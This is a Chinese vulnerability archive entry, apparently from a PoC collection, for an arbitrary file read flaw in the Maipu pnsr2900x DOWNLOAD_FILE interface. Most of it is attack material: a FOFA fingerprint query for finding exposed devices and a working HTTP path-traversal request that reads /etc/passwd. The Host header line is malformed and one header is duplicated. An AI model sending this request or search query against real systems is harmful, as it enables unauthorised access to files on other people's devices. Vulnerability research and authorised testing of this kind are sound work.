---
title: 迈普pnsr2900x系统接口DOWNLOAD_FILE任意文件读取漏洞
cve: ''
severity: 中危
type: 任意文件读取
vendor: ''
product: pnsr2900x
published: '2024-10-15'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8324.html
biupoc_url: https://poc.biu.life/ti/6NFIFmytD14tcCqPVEgRroFfTT8iYnN7ooQuFLEtXxbYpFCZ7e3K_rrIgm3CicCQcShbHMxWvrH5W_cMoZdUW7rPJhQ37ryWuayZBQellCS0LseraI6_-fP80Q
references: []
---

# 迈普pnsr2900x系统接口DOWNLOAD_FILE任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6NFIFmytD14tcCqPVEgRroFfTT8iYnN7ooQuFLEtXxbYpFCZ7e3K_rrIgm3CicCQcShbHMxWvrH5W_cMoZdUW7rPJhQ37ryWuayZBQellCS0LseraI6_-fP80Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：任意文件读取
- **影响产品**：pnsr2900x
- **收录日期**：2024-10-15
- **PoC 状态**：Public

## 描述

迈普pnsr2900x系统接口DOWNLOAD_FILE任意文件读取漏洞，可能导致敏感信息泄露、数据盗窃及其他安全风险，从而对系统和用户造成严重危害。

## PoC

```http
# 迈普pnsr2900x系统接口DOWNLOAD_FILE任意文件读取漏洞



迈普pnsr2900x系统接口DOWNLOAD_FILE任意文件读取漏洞，可能导致敏感信息泄露、数据盗窃及其他安全风险，从而对系统和用户造成严重危害。



## fofa



```javascript

body="/assets/css/ui-dialog.css"&& body="/form/formUserLogin"

```



## poc



```javascript

GET /DOWNLOAD_FILE/../../../../../../../../../../../../../../../../../../../etc/passwd HTTP/1.1

Host: User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:79.0) Gecko/20100101 Firefox/79.0

Accept-Encoding: gzip, deflate, br

Connection: keep-alive

Connection: keep-alive

```



![image-20241013140738432](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202410131407485.png)
```

独立文件：[`pocs/2024/2024_迈普pnsr2900x系统接口download-file任意文件读取漏洞.http`](../../pocs/2024/2024_迈普pnsr2900x系统接口download-file任意文件读取漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8324.html
- 无
